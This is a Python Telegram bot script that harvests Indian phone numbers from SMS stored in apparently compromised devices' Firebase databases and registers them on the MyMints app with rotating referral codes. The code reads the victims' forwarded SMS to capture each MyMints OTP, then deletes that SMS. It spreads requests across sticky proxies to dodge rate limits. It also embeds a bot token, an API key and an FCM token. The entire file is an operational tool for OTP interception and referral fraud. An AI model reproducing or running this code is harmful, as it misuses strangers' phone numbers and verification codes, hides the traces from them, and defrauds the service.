#!/usr/bin/env python3


import os
import re
import sys
import time
import io
import json
import html
import signal
import hashlib
import threading
import collections
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, quote

import requests

try:
    import telebot
    from telebot import types
except ImportError:
    telebot = None
    types = None


# ─────────────────────────────────────────────────────────────
# 1. CONFIG
# ─────────────────────────────────────────────────────────────
TELEGRAM_BOT_TOKEN = os.environ.get("BOT_TOKEN", "9233561768:AAGVJZ9nSiI5ZEN6-kxSEiVuoATMV6gAz5k")
ADMIN_IDS = [int(i) for i in os.environ.get("ADMIN_IDS", "8801243872").split(",") if i.strip().isdigit()]

DATA_DIR = os.environ.get("DATA_DIR", ".")   # Railway: volume path set karo
USERS_FILE = os.path.join(DATA_DIR, "bot_users.json")          # per-user setup (private)
USED_DB_FILE = os.path.join(DATA_DIR, "used_numbers.json")     # global, undeletable

BASE_URL = "https://api.mymints.io"
OTP_TIMEOUT = 20
OTP_SEND_MAX_ATTEMPTS = 5
OTP_SEND_RETRY_DELAY = 2.0
VERIFY_MAX_ATTEMPTS = 3
VERIFY_RETRY_DELAY = 2.0
REFERRAL_MAX_ATTEMPTS = 5
FB_TIMEOUT = 12
MANUAL_SESSION_TTL = 180
MAX_SEND_PROXIES = 5          # ek number ke liye max proxies try (429 / fail par agle proxy)

FAILED_COOLDOWN_SEC = 3600
PERMANENT_STATUSES = {"success", "old", "already", "limit"}
TEMP_STATUSES = {"fail", "otp_send_fail", "otp_timeout", "verify_fail"}
LIMIT_MARKERS = ("exceeded today", "otp request limit")

MAX_NUMBERS_PER_DEVICE = 2
MIN_PHONE_SCORE = 5
MSG_SCAN_LIMIT = 300
ONLINE_SKIP_THRESHOLD = 100

DEFAULT_SCAN_WORKERS = 2
MAX_SCAN_WORKERS = 100
DEFAULT_REG_WORKERS = 2
MAX_REG_WORKERS = 20
BATCH_COOLDOWN = 3.0

LIVE_LOG_REFRESH_SEC = 2
LIVE_LOG_TERMINAL_SEC = 1

HEADERS = {
    "accept": "application/json, text/plain, */*",
    "Accept-Encoding": "gzip",
    "app-version": "1.4.6",
    "Connection": "Keep-Alive",
    "Content-Type": "application/json",
    "device-name": "23113RKC6C",
    "device-type": "Android",
    "device-version": "Redmi",
    "fcm-token": "fbMQOlAnS_yqwF9aX7nV-8:APA91bElITXSn3204X1JF1-jMqXHmjHlUkMwoGyxCdZlE0vJDBAjcnEAGGTfiCG4I6ws0HxyV2WiMSoS4YWjtzjx60tw_7CltJeHOc7pq6zkKQ-Pig67FXo",
    "Host": "api.mymints.io",
    "software-version": "9",
    "User-Agent": "okhttp/4.12.0",
    "origin": "https://www.mymints.io",
    "referer": "https://www.mymints.io/",
    "NEW-X-API-KEY": "67359a9b3129b93400d5bfa6e5bfbc8f",
}

OTP_KEYWORDS = ["mymints", "my mints", "verification code", "mints"]
OTP_SENDERS = ["mymints", "mymnts", "mints", "mynts", "mmints"]


# ─────────────────────────────────────────────────────────────
# 2. STORAGE (per-user private + global used DB)
# ─────────────────────────────────────────────────────────────
storage_lock = threading.RLock()
users = {}      # uid(str) -> private record
used_db = {}    # phone -> record (GLOBAL, undeletable)


def online_skip_limit(uid) -> int:
    """Per-user: itne ya usse zyada online devices wala Firebase skip."""
    v = U(uid).get("online_skip_threshold", ONLINE_SKIP_THRESHOLD)
    return int(v) if isinstance(v, int) and v >= 1 else ONLINE_SKIP_THRESHOLD


def set_online_skip_limit(uid, value) -> int:
    new = min(max(1, int(value)), 10000)
    with storage_lock:
        U(uid)["online_skip_threshold"] = new
    save()
    return new


def _blank_user():
    return {
        "online_skip_threshold": ONLINE_SKIP_THRESHOLD,
        "proxies": [],
        "referral_codes": [],
        "ref_idx": 0,
        "firebases": [],
        "last_index": 0,
        "workers": {"scan_workers": DEFAULT_SCAN_WORKERS, "registration_workers": DEFAULT_REG_WORKERS},
        "stats": {},
        "referrals_by_code": {},
    }


def U(uid):
    k = str(uid)
    with storage_lock:
        if k not in users:
            users[k] = _blank_user()
        return users[k]


def _atomic_write(path, obj):
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(obj, f, indent=2, ensure_ascii=False)
    os.replace(tmp, path)


def save():
    with storage_lock:
        try:
            _atomic_write(USERS_FILE, users)
            _atomic_write(USED_DB_FILE, used_db)
        except Exception as e:
            print(f"[STORAGE] save error: {e}")


def load():
    global users, used_db
    os.makedirs(DATA_DIR, exist_ok=True)
    if os.path.exists(USERS_FILE):
        try:
            with open(USERS_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            users = data if isinstance(data, dict) else {}
        except Exception as e:
            print(f"[STORAGE] users load error: {e}")
    if os.path.exists(USED_DB_FILE):
        try:
            with open(USED_DB_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            used_db = data if isinstance(data, dict) else {}
        except Exception as e:
            print(f"[STORAGE] used DB load error: {e}")
    for uid in list(users):
        for k, v in _blank_user().items():
            users[uid].setdefault(k, v)
    save()


def is_number_used(phone: str) -> bool:
    with storage_lock:
        info = dict(used_db.get(phone) or {})
    if not info:
        return False
    st = info.get("status", "")
    if st in PERMANENT_STATUSES:
        return True
    if st in TEMP_STATUSES:
        return time.time() - info.get("ts", 0) < FAILED_COOLDOWN_SEC
    return True


def mark_used(phone, status, uid, device_id="", fb_url="", proxy=None, **extra):
    with storage_lock:
        prev = used_db.get(phone) or {}
        # never downgrade a permanent status
        if prev.get("status") in PERMANENT_STATUSES and status not in PERMANENT_STATUSES:
            return
        rec = {"status": status, "owner": str(uid), "device_id": device_id,
               "fb_url": fb_url, "ts": int(time.time())}
        if proxy:
            rec["proxy"] = proxy
        elif prev.get("proxy"):
            rec["proxy"] = prev["proxy"]
        rec.update(extra)
        used_db[phone] = rec
    save()


def bump(ctx, key):
    with storage_lock:
        s = U(ctx.uid)["stats"]
        s[key] = s.get(key, 0) + 1
        s["total_processed"] = s.get("total_processed", 0) + 1
    save()


def bump_ref(uid, code):
    with storage_lock:
        m = U(uid)["referrals_by_code"]
        m[code] = m.get(code, 0) + 1
    save()


# ─── referral codes (per user, rotation) ─────────────────
def _clean_code(c) -> str:
    return re.sub(r'[^A-Za-z0-9]', '', str(c or "")).upper()


def next_code(uid):
    r = U(uid)
    with storage_lock:
        codes = list(r["referral_codes"])
        if not codes:
            return None
        code = codes[r["ref_idx"] % len(codes)]
        r["ref_idx"] += 1
    return code


def add_codes(uid, codes) -> int:
    added = 0
    with storage_lock:
        cur = U(uid)["referral_codes"]
        for c in codes:
            if c and c not in cur:
                cur.append(c)
                added += 1
    save()
    return added


# ─── proxies (per user) ──────────────────────────────────
def _normalise_proxy(raw: str) -> str:
    raw = (raw or "").strip()
    if not raw or raw.startswith("#"):
        return ""
    if re.match(r'^(https?|socks5h?)://', raw, re.I):
        return raw
    if "@" in raw:                       # user:pass@host:port
        return "http://" + raw
    parts = raw.split(":")
    if len(parts) == 4:                  # host:port:user:pass
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    if len(parts) == 2:                  # ip:port
        return f"http://{raw}"
    return ""


def _mask(raw: str) -> str:
    return re.sub(r'//([^:/@]+):[^@]+@', r'//\1:***@', raw)


def _session_proxy(raw: str, phone: str) -> str:
    """Sticky per-number session so the same number always exits from the same IP."""
    try:
        u = urlparse(raw)
        host, port = u.hostname, u.port
    except Exception:
        return raw
    if not host:
        return raw
    sid = hashlib.md5(f"mymints:{phone}".encode()).hexdigest()[:12]
    user, pw = u.username or "", u.password or ""
    netloc_host = f"{host}:{port}" if port else host
    if user:
        base = user.split("-session-")[0]
        if "resi" in host or "redscrape" in host:
            new_user = f"{base}-session-{sid}-time-3"
        else:
            new_user = f"{base}-session-{sid}"
        netloc = f"{quote(new_user, safe='-_')}:{quote(pw, safe='-_')}@{netloc_host}"
    else:
        netloc = netloc_host
    return f"{u.scheme}://{netloc}"


def _looks_like_proxy(n: str) -> bool:
    """Strict: hostname mein dot ho aur port ho (taaki '12:30' jaisa chat text proxy na ban jaye)."""
    try:
        u = urlparse(n)
        return bool(u.hostname) and "." in u.hostname and u.port is not None
    except Exception:
        return False


def _proxy_tokens(text):
    """Text (multi-line / space / comma separated) se valid normalised proxies."""
    fb_hosts = set(detect_firebases(text))
    out = []
    for tok in re.split(r'[\s,;]+', text or ""):
        if not tok or tok in fb_hosts or "firebase" in tok.lower():
            continue
        n = _normalise_proxy(tok)
        if n and _looks_like_proxy(n):
            out.append(n)
    return out


def add_proxies(uid, text):
    """Auto-detect proxies from any text (ip:port, host:port:user:pass, scheme://...). One per line OK."""
    r = U(uid)
    added = 0
    with storage_lock:
        existing = set(r["proxies"])
        for n in _proxy_tokens(text):
            if n not in existing:
                r["proxies"].append(n)
                existing.add(n)
                added += 1
    save()
    return added, len(r["proxies"])


def choose_proxy(uid, phone):
    """One number -> one proxy (sticky). Used again for retries of the same number."""
    proxies = list(U(uid)["proxies"])
    if not proxies:
        return None
    with storage_lock:
        prev = (used_db.get(phone) or {}).get("proxy")
    if prev and prev in proxies:
        return prev
    idx = int(hashlib.md5(phone.encode()).hexdigest(), 16) % len(proxies)
    return proxies[idx]


def test_one_proxy(raw):
    t0 = time.time()
    try:
        r = requests.get(BASE_URL, proxies={"http": raw, "https": raw}, timeout=15,
                         headers={"User-Agent": "okhttp/4.12.0"})
        ms = int((time.time() - t0) * 1000)
        return r.status_code < 500, f"HTTP {r.status_code} · {ms}ms"
    except Exception as e:
        return False, type(e).__name__


# ─── firebases (per user) ────────────────────────────────
_FB_RE = re.compile(r'https?://[A-Za-z0-9\-\.]+\.(?:com|app)\b', re.I)


def detect_firebases(text):
    """Auto-detect firebase base URLs (https ... .com / .app) from any text."""
    return list(dict.fromkeys(u.rstrip("/") for u in _FB_RE.findall(text or "")))


def add_firebases(uid, text):
    urls = detect_firebases(text)
    r = U(uid)
    added = 0
    with storage_lock:
        existing = set(r["firebases"])
        for u in urls:
            if u not in existing:
                r["firebases"].append(u)
                existing.add(u)
                added += 1
    save()
    return added, len(r["firebases"])


# ─── per-user runtime context ────────────────────────────
class Limiter:
    def __init__(self, n):
        self.n = max(1, int(n))
        self.cur = 0
        self.cv = threading.Condition()

    def set(self, n):
        with self.cv:
            self.n = max(1, int(n))
            self.cv.notify_all()

    def acquire(self):
        with self.cv:
            while self.cur >= self.n:
                self.cv.wait(1.0)
            self.cur += 1

    def release(self):
        with self.cv:
            self.cur -= 1
            self.cv.notify_all()


class Ctx:
    def __init__(self, uid):
        self.uid = str(uid)
        self.logs = collections.deque(maxlen=3000)
        self.stop = threading.Event()
        self.thread = None
        self.lock = threading.Lock()
        self.st = {"running": False, "active_fb": "", "done_fb": 0, "total_fb": 0,
                   "current": "", "q_done": 0, "q_total": 0}
        w = U(uid)["workers"]
        self.scan_lim = Limiter(w["scan_workers"])
        self.reg_lim = Limiter(w["registration_workers"])
        self.manual = {}
        self.rr = 0                       # round-robin counter for proxy sequencing


ctxs = {}
ctx_lock = threading.Lock()


def C(uid) -> Ctx:
    k = str(uid)
    with ctx_lock:
        if k not in ctxs:
            ctxs[k] = Ctx(k)
        return ctxs[k]


def log(ctx, msg, level="INFO"):
    ts = datetime.now().strftime("%H:%M:%S")
    clean = re.sub(r'\x1b\[[0-9;]*[a-zA-Z]', '', str(msg)).strip()
    ctx.logs.append(f"[{ts}] [{level}] {clean}")


def set_worker(uid, kind, value) -> int:
    key = "scan_workers" if kind == "scan" else "registration_workers"
    mx = MAX_SCAN_WORKERS if kind == "scan" else MAX_REG_WORKERS
    new = min(max(1, int(value)), mx)
    with storage_lock:
        U(uid)["workers"][key] = new
    save()
    ctx = C(uid)
    (ctx.scan_lim if kind == "scan" else ctx.reg_lim).set(new)
    log(ctx, f"[WORKERS] {kind} = {new}", "WORKERS")
    return new


def full_reset(uid):
    """Clears THIS user's setup only. Used-number DB is never touched."""
    ctx = C(uid)
    ctx.stop.set()
    with storage_lock:
        users[str(uid)] = _blank_user()
    save()
    with ctx_lock:
        ctxs.pop(str(uid), None)


def setup_status(uid):
    r = U(uid)
    if not r["proxies"]:
        return "proxy"
    if not r["referral_codes"]:
        return "referral"
    if not r["firebases"]:
        return "firebase"
    return None


# ─────────────────────────────────────────────────────────────
# 3. DEVICE PHONE EXTRACTION (deep scan)
# ─────────────────────────────────────────────────────────────
_PHONE_KEY_HINTS = ("num", "mob", "phone", "sim", "msisdn", "contact", "tel")

# ── Same scoring rules as the NXT dashboard (extractNumbersWithScore in JS) ──
_RE_L1 = [   # +12
    re.compile(r'(?:your|aapka|aap\s*ka|आपका|आपके|aapke)\s*(?:jio|airtel|vi|vodafone|idea|bsnl|mobile|sim|phone|whatsapp|account|a\/c|ac)?\s*(?:number|no\.?|नंबर|मोबाइल|फ़ोन)?\s*(?:is|hai|है|:|=|\s)\s*([6-9]\d{9})\b', re.I),
    re.compile(r'\b([6-9]\d{9})\b\s*(?:is|hai|है)\s*(?:your|aapka|aap\s*ka|आपका|registered|linked|saved|updated)\s*(?:jio|airtel|vi|bsnl|mobile|sim|phone|whatsapp|number|no\.?|नंबर)', re.I),
    re.compile(r'(?:registered|linked|saved|updated|new|active|primary)\s*(?:mobile|number|no\.?|नंबर|sim|phone|whatsapp)\s*(?:number|no\.?)?\s*(?:is|hai|है|:|=|\s)\s*([6-9]\d{9})', re.I),
    re.compile(r'(?:your\s+)?(?:jio|airtel|vi|vodafone|idea|bsnl)\s*(?:number|no\.?|नंबर|mobile|sim|phone)\s*(?:is|hai|है|:|=|\s)\s*([6-9]\d{9})', re.I),
    re.compile(r'(?:this\s+is|यह)\s*(?:your|aapka|aap\s*ka)\s*(?:new\s*)?(?:jio|airtel|vi|bsnl|mobile|sim|phone|whatsapp)?\s*(?:number|no\.?|नंबर)?\s*[:=]?\s*([6-9]\d{9})', re.I),
]
_RE_L2 = [   # +8
    re.compile(r'(?:a\/c|account|ac|sim|number|नंबर)\s*(?:number|no\.?|नंबर)?\s*(?:is|hai|है|:|=)\s*([6-9]\d{9})', re.I),
    re.compile(r'([6-9]\d{9})\s*(?:par|pe|पर|पे)\s*(?:recharge|plan|pack|activated|activate|offer|किया|करें)', re.I),
    re.compile(r'(?:recharge|plan|pack|activated|activate|offer|किया|करें)\s*(?:on|par|pe|पर|पे)?\s*([6-9]\d{9})', re.I),
    re.compile(r'(?:successfully\s+)?(?:recharged|activated|linked|added|updated)\s*([6-9]\d{9})', re.I),
    re.compile(r'([6-9]\d{9})\s*(?:successfully\s+)?(?:recharged|activated|linked|added|updated)', re.I),
    re.compile(r'(?:send|sent|transfer|transferred)\s*(?:to|from)\s*([6-9]\d{9})', re.I),
    re.compile(r'(?:call|missed|received)\s*(?:from|to|on)?\s*([6-9]\d{9})', re.I),
]
_RE_L3 = [   # +5
    re.compile(r'(?:number|no\.?|नंबर|mobile|sim|phone|whatsapp|a\/c|account|jio|airtel|vi|bsnl|वोडाफोन|एयरटेल)\s+([6-9]\d{9})', re.I),
    re.compile(r'([6-9]\d{9})\s+(?:number|no\.?|नंबर|mobile|sim|phone|whatsapp|a\/c|account|jio|airtel|vi|bsnl)', re.I),
    re.compile(r'([6-9]\d{9})\s*(?:ka|ke|ki|का|के|की|को|से|par|pe|पर|पे)', re.I),
]
_RE_AMOUNT = re.compile(r'(?:rs\.?|₹|inr|rupees|रुपये|amount|amt|cost|price|balance|deducted|credited|debited|paid|payment|txn|transaction|order|invoice|bill|total|subtotal|points|score|reward)', re.I)
_RE_OTP = re.compile(r'(?:otp|code|verification|verify|pin|password|passcode|शपथ|cvv|secret|token)', re.I)
_RE_DATE = re.compile(r'(?:\bdate\b|\btime\b|\byear\b|\bmonth\b|\bday\b|\bjan\b|\bfeb\b|\bmar\b|\bapr\b|\bmay\b|\bjun\b|\bjul\b|\baug\b|\bsep\b|\boct\b|\bnov\b|\bdec\b|\d{2}[-\/]\d{2}[-\/]\d{2,4}|\d{1,2}:\d{2})', re.I)
_RE_STRONG = re.compile(r'(?:number|no\.?|नंबर|mobile|sim|phone|whatsapp|a\/c|account|jio|airtel|vi|bsnl|registered|linked|saved|updated)', re.I)
_RE_ALL10 = re.compile(r'(?<!\d)([6-9]\d{9})(?!\d)')
_RE_MULTI = re.compile(r'([6-9]\d{9})\s*(?:&|,|and|aur|और|\/)\s*([6-9]\d{9})', re.I)


def _valid_indian(n):
    return bool(n) and len(n) == 10 and n[0] in "6789" and n.isdigit()


def _clean_num(raw):
    if raw is None:
        return None
    c = re.sub(r'[^0-9]', '', str(raw))
    if c.startswith("91") and len(c) == 12:
        c = c[2:]
    if c.startswith("0") and len(c) == 11:
        c = c[1:]
    return c if _valid_indian(c) else None


def _walk_phones(obj, key="", out=None, depth=0):
    """Deep walk: device record ke andar kisi bhi phone-like key ki value."""
    if out is None:
        out = []
    if depth > 8:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            _walk_phones(v, str(k).lower(), out, depth + 1)
    elif isinstance(obj, list):
        for v in obj:
            _walk_phones(v, key, out, depth + 1)
    elif any(h in key for h in _PHONE_KEY_HINTS):
        n = _clean_num(obj)
        if n:
            out.append(n)
    return out


def extract_numbers_with_score(text):
    """Returns {number: score}. Same weights as the JS: L1=12, L2=8, L3=5, plain=2, multi=7."""
    text = str(text or "")
    scores = {}

    def add(n, s):
        if _valid_indian(n):
            scores[n] = scores.get(n, 0) + s

    for pats, w in ((_RE_L1, 12), (_RE_L2, 8), (_RE_L3, 5)):
        for pat in pats:
            for m in pat.finditer(text):
                if m.group(1):
                    add(m.group(1), w)

    for m in _RE_ALL10.finditer(text):
        n = m.group(1)
        ctx = (text[max(0, m.start() - 70): m.start()] + " " + text[m.end(): m.end() + 70]).lower()
        if not _RE_STRONG.search(ctx):
            if _RE_AMOUNT.search(ctx) or _RE_OTP.search(ctx) or _RE_DATE.search(ctx):
                continue
        add(n, 2)

    for m in _RE_MULTI.finditer(text):
        add(m.group(1), 7)
        add(m.group(2), 7)
    return scores


def _msg_body(item):
    return str(item.get("message") or item.get("body") or item.get("text") or
               item.get("msg") or item.get("content") or item.get("sms") or "")


def _device_known_numbers(info):
    """Device record se seedhe numbers: custom/sims[].phoneNumber, mobNo (JS getAllNumbers ke order mein)."""
    nums = []

    def add(x):
        n = _clean_num(x)
        if n and n not in nums:
            nums.append(n)

    if isinstance(info, dict):
        sims = info.get("sims") or info.get("simInfo") or []
        if isinstance(sims, dict):
            sims = list(sims.values())
        if isinstance(sims, list):
            for s in sims:
                if isinstance(s, dict):
                    add(s.get("phoneNumber") or s.get("phone") or s.get("number"))
                elif isinstance(s, str):
                    add(s)
        add(info.get("mobNo"))
    return nums


def _score_items(items, existing, recency_boost=True):
    """items: list of message dicts (newest first). Returns {number: score} using NXT scoring."""
    scores = {}
    for i, item in enumerate(items):
        body = _msg_body(item)
        if not body:
            continue
        recency = ((5 - i) * 2 if i < 5 else 0) if recency_boost else 0
        for n, s in extract_numbers_with_score(body).items():
            if n not in existing:
                scores[n] = scores.get(n, 0) + s + recency
    return scores


def _sorted_dict_items(data):
    """Dict of messages -> list newest first (numeric key desc)."""
    if not isinstance(data, dict):
        return []
    pairs = [(k, v) for k, v in data.items() if isinstance(v, dict)]
    pairs.sort(key=lambda kv: int(kv[0]) if str(kv[0]).isdigit() else 0, reverse=True)
    return [v for _, v in pairs]


# Firebase paths jahan device ke SMS/OTP/number ho sakte hain (deep scan)
_DEVICE_SMS_PATHS = ["messages/{id}", "forwardSms/{id}", "smsForward/{id}", "sms_forward/{id}",
                     "otps/{id}", "profex_incoming/{id}", "clients/{id}/messages", "clients/{id}/sms"]


def device_phones(fb_url, hid, info, bot_map):
    """
    Multi-logic deep scan. Priority:
      1. device record (sims / mobNo / any phone-like key)  -> score 1000
      2. bot_users mapping (selected_device_id)              -> score 900
      3. SMS-based NXT scoring across all device SMS paths   -> score from regex
      4. raw fallback: any 10-digit 6-9 number in device JSON -> low score, used only if nothing else
    """
    existing = _device_known_numbers(info)
    if hid in bot_map and bot_map[hid] not in existing:
        existing.append(bot_map[hid])
    for n in _walk_phones(info):
        if n not in existing:
            existing.append(n)
    if len(existing) >= MAX_NUMBERS_PER_DEVICE:
        return existing[:MAX_NUMBERS_PER_DEVICE]

    scores = {}
    for tmpl in _DEVICE_SMS_PATHS:
        data = _fb(f"{fb_url}/{tmpl.format(id=hid)}.json")
        if not isinstance(data, dict):
            continue
        for n, s in _score_items(_sorted_dict_items(data), existing).items():
            scores[n] = scores.get(n, 0) + s

    ranked = sorted(scores, key=scores.get, reverse=True)
    result = existing + ranked

    if len(result) < MAX_NUMBERS_PER_DEVICE:          # raw fallback
        raw = {}
        for src in (info, _fb(f"{fb_url}/messages/{hid}.json")):
            if not src:
                continue
            txt = json.dumps(src, ensure_ascii=False)
            for m in _RE_ALL10.finditer(txt):
                n = m.group(1)
                if n not in result:
                    raw[n] = raw.get(n, 0) + 1
        result += sorted(raw, key=raw.get, reverse=True)

    return result[:MAX_NUMBERS_PER_DEVICE]


def scan_firebase(ctx, fb_url):
    """Returns {phone: {device_id, fb_url}} or {} (skipped / nothing)."""
    bot_map = {}
    bu = _fb(f"{fb_url}/bot_users.json")
    if isinstance(bu, dict):
        for k, info in bu.items():
            num = _clean_num(k)
            if num and isinstance(info, dict):
                did = info.get("selected_device_id") or info.get("deviceId")
                if did:
                    bot_map.setdefault(did, num)

    clients = _fb(f"{fb_url}/clients.json")
    if not isinstance(clients, dict):
        clients = _fb(f"{fb_url}/devices.json") or {}
    online = [(h, i) for h, i in clients.items()
              if isinstance(i, dict) and (i.get("status") is True or i.get("status") == "online")]

    thr = online_skip_limit(ctx.uid)
    if len(online) >= thr:
        log(ctx, f"[SKIP] {fb_url} has {len(online)} online devices (>= {thr}) — skipped", "SKIP")
        return {}
    log(ctx, f"[SCAN] online {len(online)} / {len(clients)} devices", "SCAN")

    result, lock = {}, threading.Lock()

    def work(hid, info):
        if ctx.stop.is_set():
            return
        phones = device_phones(fb_url, hid, info, bot_map)
        with lock:
            for p in phones:
                result.setdefault(p, {"device_id": hid, "fb_url": fb_url})

    with ThreadPoolExecutor(max_workers=30) as ex:
        list(ex.map(lambda kv: work(*kv), online))
    log(ctx, f"[SCAN] {len(result)} unique numbers found", "SCAN")
    return result


# ─────────────────────────────────────────────────────────────
# 4. FIREBASE HTTP + OTP CAPTURE
# ─────────────────────────────────────────────────────────────
def _fb(url, params=None):
    try:
        r = requests.get(url, params=params or {}, timeout=FB_TIMEOUT)   # Firebase: direct, not via proxy
        if r.status_code == 200 and r.text not in ("null", "", "false"):
            return r.json()
    except Exception:
        pass
    return None


def _fb_delete_safe(fb_url, path, msg_key, expected_marker) -> bool:
    node = f"{fb_url}/{path}/{msg_key}.json"
    try:
        r = requests.get(node, timeout=10)
        if r.status_code != 200:
            return False
        cur = r.json()
    except Exception:
        return False
    if not isinstance(cur, dict):
        return False
    if expected_marker.lower() not in _msg_body(cur).lower():
        return False
    try:
        return requests.delete(node, timeout=10).status_code in (200, 204)
    except Exception:
        return False


_MYMINTS_RE = re.compile(r'\bmy\s?mints\b', re.I)


def is_mymints_otp(sender: str, body: str) -> bool:
    """Sirf wahi message jisme 'MyMints' likha ho. Dusre services ke 'verification code' ignore."""
    return bool(_MYMINTS_RE.search(body or ""))


# Order matters: most specific first.
_OTP_RES = [
    # JK-CHNDCO-S  -> CHNDCO  (alphanumeric code wrapped in prefix/suffix)
    re.compile(r'\b[A-Z]{1,5}-([A-Z0-9]{4,10})-[A-Z0-9]{1,3}\b'),
    # "code for MyMints is 966455" / "code is ABC123"  (must contain a digit if alnum)
    re.compile(r'code\s+(?:for\s+\w+\s+)?is[:\s]+((?=[A-Z0-9]*\d)[A-Z0-9]{4,10})\b', re.I),
    re.compile(r'\b(\d{6})\b'),
    re.compile(r'\b(\d{4,8})\b'),
]


def extract_otp(body):
    for pat in _OTP_RES:
        m = pat.search(body or "")
        if m:
            return m.group(1)
    return None


def _sort_key(k, v):
    return int(k) if str(k).isdigit() else 0


def _ts_ms(ts):
    """Normalise a timestamp to ms. Small ids (1..N) are not timestamps -> None."""
    digits = re.sub(r'\D', '', str(ts or ""))[:13]
    if not digits:
        return None
    n = int(digits)
    if 10**9 <= n < 10**10:       # seconds
        return n * 1000
    if n >= 10**12:               # milliseconds
        return n
    return None


def fb_poll_otp(ctx, fb_url, mobile, device_id, after_ts, timeout=OTP_TIMEOUT):
    num91 = "91" + mobile
    paths = list(dict.fromkeys([
        f"messages/{device_id}", f"messages/{num91}", f"messages/{mobile}",
        f"forwardSms/{device_id}", f"smsForward/{device_id}", f"sms_forward/{device_id}",
        f"otps/{device_id}", f"otps/{num91}", f"profex_incoming/{device_id}",
        f"clients/{device_id}/messages", f"clients/{device_id}/sms",
        f"All_Users/{device_id}", f"All_User/{device_id}",
        f"{device_id}", num91, mobile,
    ]))
    start = time.time()
    while time.time() - start < timeout:
        if ctx.stop.is_set():
            return None
        for path in paths:
            data = _fb(f"{fb_url}/{path}.json")
            if not isinstance(data, dict):
                continue
            items = [(k, v) for k, v in data.items() if isinstance(v, dict)]
            items.sort(key=lambda kv: _sort_key(kv[0], kv[1]), reverse=True)
            for k_str, item in items[:10]:
                body = _msg_body(item)
                if not body:
                    continue
                sender = str(item.get("sender") or item.get("from") or item.get("address")
                             or item.get("SenderName") or "")
                ts = _ts_ms(item.get("timestamp") or item.get("id"))
                if ts is not None and ts < after_ts - 60_000:
                    continue
                if not is_mymints_otp(sender, body):
                    continue
                otp = extract_otp(body)
                if otp:
                    log(ctx, f"[POLL] ✓ OTP={otp} | sender={sender[:15]} | raw={body[:60]!r}", "POLL")
                    if _fb_delete_safe(fb_url, path, k_str, otp):
                        log(ctx, "[DELETE] ✓ OTP SMS removed from Firebase", "POLL")
                    return otp
        time.sleep(1)
    return None


# ─────────────────────────────────────────────────────────────
# 5. MYMINTS API (every call through ONE proxy, no direct fallback)
# ─────────────────────────────────────────────────────────────
def _msg(d):
    data = d.get("data") if isinstance(d.get("data"), dict) else {}
    return str(data.get("message") or d.get("message") or "")


def api_post(path, proxy, body, token=None, timeout=25):
    if not proxy:
        raise RuntimeError("no proxy")
    h = dict(HEADERS)
    if token:
        h["authorization"] = f"Bearer {token}"
    r = requests.post(BASE_URL + path, json=body, headers=h,
                      proxies={"http": proxy, "https": proxy}, timeout=timeout)
    try:
        d = r.json()
    except Exception:
        d = {}
    return r.status_code, (d if isinstance(d, dict) else {})


def validate_referral(uid, code) -> bool:
    raw = choose_proxy(uid, f"validate:{uid}") or (U(uid)["proxies"] or [None])[0]
    if not raw:
        return False
    proxy = _session_proxy(raw, f"validate:{uid}")
    for payload in ({"code": code}, {"referral_code": code}, {"referralCode": code}):
        try:
            _, d = api_post("/api/v1/users/validate/referral", proxy, payload, timeout=20)
            data = d.get("data") if isinstance(d.get("data"), dict) else {}
            if d.get("success") and data.get("exists"):
                return True
            msg = _msg(d).lower()
            if any(x in msg for x in ("not exist", "invalid", "expired")):
                break
        except Exception:
            continue
    return False


def send_otp(ctx, phone, proxy) -> str:
    """Returns 'ok' | 'limit' | 'fail'. 'limit' is permanent. Never switches proxy."""
    last = ""
    for attempt in range(1, OTP_SEND_MAX_ATTEMPTS + 1):
        try:
            code, d = api_post("/api/v1/otp/mobile", proxy, {"mobile": phone, "phone_code": "+91"})
            if d.get("success"):
                log(ctx, f"[OTP SEND] ✓ {phone} (try {attempt})", "OTP")
                return "ok"
            msg = _msg(d) or f"HTTP {code}"
            low = msg.lower()
            log(ctx, f"[OTP SEND] ✗ {phone} HTTP={code} {msg[:90]}", "OTP")
            if any(m in low for m in LIMIT_MARKERS):
                return "limit"
            if any(x in low for x in ("invalid", "not exist", "blocked", "banned")):
                return "fail"
            last = msg
        except Exception as e:
            last = type(e).__name__
            log(ctx, f"[OTP SEND] ✗ {phone} try {attempt}: {last}", "OTP")
        time.sleep(OTP_SEND_RETRY_DELAY)
    log(ctx, f"[OTP SEND] ✗✗ {phone} all tries failed | {last}", "OTP")
    return "fail"


_RATE_MARKERS = ("lot of requests", "too many requests", "try again in", "rate limit")


def _send_once(phone, proxy):
    """Ek proxy se ek OTP try. Returns (status, msg): ok | limit | rate | fail."""
    try:
        code, d = api_post("/api/v1/otp/mobile", proxy, {"mobile": phone, "phone_code": "+91"})
    except Exception as e:
        return "fail", type(e).__name__
    if d.get("success"):
        return "ok", ""
    msg = _msg(d) or f"HTTP {code}"
    low = msg.lower()
    if any(m in low for m in LIMIT_MARKERS):
        return "limit", msg          # aaj ki limit: permanent, dusre proxy se nahi
    if code == 429 or any(m in low for m in _RATE_MARKERS):
        return "rate", msg           # thodi der baad wala error: agle proxy se try
    return "fail", msg


def proxy_order_for(ctx, phone):
    """Naye number ko round-robin se agla proxy. Retry ho to pehle wahi proxy jo pehle bind tha."""
    proxies = list(U(ctx.uid)["proxies"])
    if not proxies:
        return []
    with storage_lock:
        prev = (used_db.get(phone) or {}).get("proxy")
    with ctx.lock:
        start = ctx.rr % len(proxies)
        ctx.rr += 1
    order = proxies[start:] + proxies[:start]
    if prev in proxies:
        order = [prev] + [p for p in order if p != prev]
    return order


def send_otp_rotating(ctx, phone, raw_proxies):
    """
    Order ke proxies ek-ek karke try: ok -> ruk jao. limit -> permanent, ruk jao.
    rate/fail -> agle proxy se (max MAX_SEND_PROXIES).
    Returns (status, raw_proxy_used).
    """
    for idx, raw in enumerate(raw_proxies[:MAX_SEND_PROXIES], 1):
        status, msg = _send_once(phone, _session_proxy(raw, phone))
        if status == "ok":
            log(ctx, f"[OTP SEND] ✓ {phone} via {_mask(raw)} (proxy {idx})", "OTP")
            return "ok", raw
        log(ctx, f"[OTP SEND] ✗ {phone} proxy {idx} {status}: {msg[:80]}", "OTP")
        if status == "limit":
            return "limit", raw
        time.sleep(OTP_SEND_RETRY_DELAY)
